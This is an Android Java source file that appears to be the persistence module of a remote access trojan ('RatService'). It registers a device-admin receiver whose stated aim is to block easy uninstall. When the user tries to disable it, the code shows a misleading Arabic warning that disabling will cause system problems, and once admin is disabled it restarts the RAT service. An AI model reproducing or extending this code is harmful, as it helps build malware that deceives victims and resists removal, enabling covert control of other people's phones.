package com.verrat.client.modules;

import android.app.admin.DeviceAdminReceiver;
import android.content.Context;
import android.content.Intent;

/**
 * Device Admin receiver — when active, prevents easy uninstall.
 * User must disable Device Admin in Settings > Security first.
 */
public class DeviceAdminReceiver extends android.app.admin.DeviceAdminReceiver {
    @Override
    public void onEnabled(Context ctx, Intent intent) {
        // Device admin enabled
    }

    @Override
    public CharSequence onDisableRequested(Context ctx, Intent intent) {
        return "تحذير: تعطيل هذه الميزة قد يتسبب في مشاكل في النظام.";
    }

    @Override
    public void onDisabled(Context ctx, Intent intent) {
        // Device admin disabled — restart service
        ctx.startService(new Intent(ctx,
            com.verrat.client.service.RatService.class));
    }
}
